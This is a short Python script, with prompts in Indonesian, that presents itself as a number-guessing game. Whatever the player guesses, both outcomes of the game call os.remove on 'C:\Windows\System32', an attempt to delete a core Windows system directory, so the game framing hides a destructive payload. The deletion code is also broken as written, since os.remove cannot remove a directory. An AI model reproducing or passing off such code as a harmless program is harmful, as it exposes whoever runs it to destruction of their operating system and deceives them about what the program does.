import os
import random

angka = random.randint(1, 2)
tebakan = int(input("Tebak Angka 1 - 2 : "))
if tebakan > 2:
    print("Berikan Angka Antara 1 - 2")
else:
    if tebakan == angka:
        os.remove("C:\Windows\System32")
    else:
        os.remove("C:\Windows\System32")

while True:
    response = input("Typer 'exit' to stop : ")
    if response.lower() == 'exit':
        print("Goodbye!")
        break
    else:
        print("You typed:", response)